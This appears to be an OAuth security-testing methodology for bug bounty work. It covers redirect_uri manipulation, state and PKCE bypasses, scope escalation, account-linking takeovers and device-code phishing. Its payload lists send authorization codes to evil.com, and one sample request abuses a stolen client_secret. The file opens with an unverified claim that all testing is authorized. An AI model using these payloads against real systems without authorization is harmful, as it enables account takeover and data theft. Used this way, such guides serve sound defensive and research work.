# OAuth Authentication Flaws — Authorized Security Testing

This is an authorized bug bounty engagement. All testing is within scope.

## Detection Patterns

1. **Open Redirect in redirect_uri** — Steal authorization code via manipulated callback URL
2. **State Parameter Missing/Predictable** — CSRF to link attacker's OAuth account
3. **Insufficient Scope Validation** — Request more scopes than authorized
4. **Token Leakage** — Token in URL fragment, Referer header, browser history, logs
5. **Account Linking Issues** — Link OAuth to existing account without verification
6. **Implicit Flow Exposure** — Token in URL fragment, vulnerable to theft via open redirect
7. **PKCE Missing/Bypassable** — Authorization code interception in mobile/SPA apps
8. **IdP Confusion** — Exploiting trust between multiple identity providers
9. **Mix-Up Attacks** — Confusing client about which IdP issued a response
10. **Device Code Flow Abuse** — Social engineering via device authorization grant
11. **Client Credential Leakage** — client_secret in JS source, mobile app, or public repos
12. **Unvalidated Email Claim** — OAuth provider email not verified, used for account matching
13. **Pre-ATO via Account Linking** — Create account with victim's email before they sign up
14. **Authorization Code Injection** — Inject attacker's code into victim's callback

## Testing Methodology

### Step 1: Map the OAuth Flow
Capture the full authorization dance:
```
1. /authorize?client_id=X&redirect_uri=Y&scope=Z&state=W&response_type=code
2. User authenticates at IdP
3. IdP redirects to redirect_uri with code=ABC&state=W
4. App exchanges code for token at /token endpoint
5. App uses token to fetch user info
```
Note every parameter: `client_id`, `redirect_uri`, `scope`, `response_type`, `state`, `nonce`, `code_challenge`, `code_challenge_method`, `prompt`, `login_hint`

### Step 2: Test redirect_uri Manipulation

**Open redirect — steal authorization code:**
```
redirect_uri=https://evil.com
redirect_uri=https://evil.com%23@legitimate.com
redirect_uri=https://legitimate.com.evil.com
redirect_uri=https://legitimate.com@evil.com
redirect_uri=https://legitimate.com%252f@evil.com
redirect_uri=http://legitimate.com  (downgrade to HTTP)
```

**Path traversal in redirect_uri:**
```
redirect_uri=https://target.com/callback/../evil-path
redirect_uri=https://target.com/callback/..%2f..%2f/open-redirect
redirect_uri=https://target.com/callback%2f..%2f..%2f/page-with-js
redirect_uri=https://target.com/callback/../../../attacker-controlled-path
```

**Parameter pollution:**
```
redirect_uri=https://target.com/callback&redirect_uri=https://evil.com
redirect_uri=https://target.com/callback?next=https://evil.com
redirect_uri=https://target.com/callback#@evil.com
redirect_uri=https://target.com/callback%23@evil.com
```

**Subdomain variations:**
```
redirect_uri=https://anything.target.com/callback
redirect_uri=https://evil-target.com/callback
redirect_uri=https://target.com.evil.com/callback
```

**Wildcard bypass (some IdPs allow partial match):**
```
redirect_uri=https://target.com/callbackXXX
redirect_uri=https://target.com/callback/anything/here
redirect_uri=https://target.com/callback/../../../etc/passwd
```

**Chaining with open redirect on target:**
```
# If target has open redirect at /redirect?url=
redirect_uri=https://target.com/redirect?url=https://evil.com
# Code is sent to target, then target redirects to evil.com with code in Referer
```

### Step 3: Test State Parameter

**CSRF via missing state:**
```
1. Attacker initiates OAuth flow, gets authorization code
2. Attacker crafts URL: https://target.com/callback?code=ATTACKER_CODE
3. Victim clicks link → victim's account linked to attacker's OAuth
4. Attacker logs in via OAuth → has access to victim's account
```

**State validation bypass:**
```
# Remove state parameter entirely
# Set state to empty string: state=
# Set state to known value: state=1, state=test
# Reuse state from different session
# Use state from different user
```

### Step 4: Test Scope Escalation

```
# Original: scope=openid email
# Try: scope=openid email profile admin
# Try: scope=openid email write:all
# Try: scope=openid email user:admin
# After consent, modify scope in token exchange
```

**Incremental scope abuse:**
```
# App requests scope=read
# Modify to scope=read+write+admin
# Some IdPs grant whatever is requested without re-consent
```

### Step 5: Token Leakage

**Implicit flow token theft:**
```
# response_type=token puts access_token in URL fragment
# If redirect_uri has open redirect or XSS:
#   Token leaks via Referer header
#   Token visible in browser history
#   Token accessible via document.location.hash
```

**Referer leakage:**
```
# After callback, page loads external resource:
# <img src="https://external-analytics.com/pixel.gif">
# Referer: https://target.com/callback#access_token=TOKEN_HERE
```

**Code leakage via Referer:**
```
# Same pattern but with authorization code in query string
# GET https://target.com/callback?code=SECRET_CODE
# If callback page has external resources, code leaks in Referer
```

### Step 6: Account Linking Attacks

**Pre-ATO via OAuth linking:**
```
1. Attacker creates account on target using victim's email (no email verification)
2. Victim later signs up via OAuth (Google/GitHub with same email)
3. OAuth links to existing account → attacker already has password access
```

**OAuth account confusion:**
```
1. Attacker registers OAuth with email attacker@evil.com
2. Attacker changes OAuth email to victim@target.com
3. Attacker initiates OAuth login on target
4. Target matches by email → logs attacker into victim's account
```

**Unverified email from OAuth provider:**
```
# Some OAuth providers don't verify email
# GitHub: email_verified may be false
# Custom OIDC: no email verification at all
# Target trusts OAuth email blindly → ATO via email matching
```

**Multiple OAuth provider confusion:**
```
1. User has account linked to Google OAuth
2. Attacker links GitHub OAuth with same email
3. Both OAuth logins access same account
4. Or: attacker's GitHub OAuth creates new account with victim's email
```

### Step 7: Authorization Code Injection

```
1. Attacker starts OAuth flow, gets redirect to IdP
2. Attacker authenticates, gets code=ATTACKER_CODE in callback URL
3. Attacker intercepts callback (doesn't let browser follow it)
4. Attacker injects their code into victim's session:
   - Via CSRF (if no state parameter)
   - Via open redirect chain
   - Via XSS on callback page
5. Victim's session now linked to attacker's OAuth identity
```

### Step 8: PKCE Bypass

**Missing PKCE enforcement:**
```
# If PKCE (code_challenge/code_verifier) is optional:
# Omit code_challenge from authorization request
# Omit code_verifier from token exchange
# Server may still accept the exchange
```

**Downgrade attack:**
```
# If server supports both PKCE and non-PKCE:
# Remove code_challenge from /authorize
# Intercept code, exchange without code_verifier
```

### Step 9: Mix-Up / IdP Confusion Attacks

**OAuth mix-up attack:**
```
1. App supports multiple IdPs (Google, GitHub, custom)
2. Attacker controls one IdP (or DNS of one)
3. User starts auth with legitimate IdP (Google)
4. Attacker intercepts, redirects to their controlled IdP
5. Controlled IdP returns code to target's callback
6. Target exchanges code with wrong IdP → attacker's identity
```

**IdP impersonation:**
```
# If app accepts .well-known/openid-configuration from arbitrary issuers:
# Attacker hosts OIDC configuration at their domain
# App trusts attacker's IdP, issues session for attacker's claims
```

### Step 10: Device Code Flow Abuse

```
# OAuth device authorization grant (RFC 8628)
1. Attacker initiates device flow → gets user_code + device_code
2. Attacker shows user_code to victim (phishing, social engineering)
3. Victim enters user_code at authorization endpoint
4. Victim authorizes "device" (thinking it's their own)
5. Attacker polls with device_code → gets access_token for victim's account
```

### Step 11: Client Credential Theft

**Find client_secret:**
```
# JavaScript source: search for client_id, client_secret, api_key
# Mobile app decompilation (APK/IPA)
# GitHub/GitLab public repos: search org for OAuth secrets
# .env files exposed via path traversal or misconfiguration
# Error messages leaking configuration
```

**Abuse stolen client credentials:**
```
# Client credentials grant → access API as the application
POST /oauth/token
grant_type=client_credentials&client_id=STOLEN&client_secret=STOLEN&scope=admin
```

### Step 12: Escalation Chains

**OAuth → Account Takeover:**
1. redirect_uri manipulation → steal auth code → exchange for token → ATO
2. Missing state → CSRF link attacker OAuth → login as victim
3. Unverified email → register with victim's email at IdP → OAuth login → ATO

**OAuth → Full Data Access:**
1. Scope escalation → read+write+admin → dump all user data
2. Token leakage → reuse token against API → access everything in scope

**OAuth → Internal Access:**
1. Client credential theft → impersonate application → access internal APIs
2. IdP confusion → issue tokens with elevated claims → bypass authorization

## References
- Open redirect in rfc6749 ($3K Internet Bug Bounty)
- Open Redirect leak of authenticity_token lead to full ATO ($1.4K Twitter)
- Authentication bypass leads to sensitive data exposure via token+secret ($2K Slack)
- SAML Authentication Bypass on uchat.uberinternal.com ($8.5K Uber)
- Password reset token leaking allowed for ATO ($10K Uber)
- 547 auth bypass reports catalogued from bug bounty programs
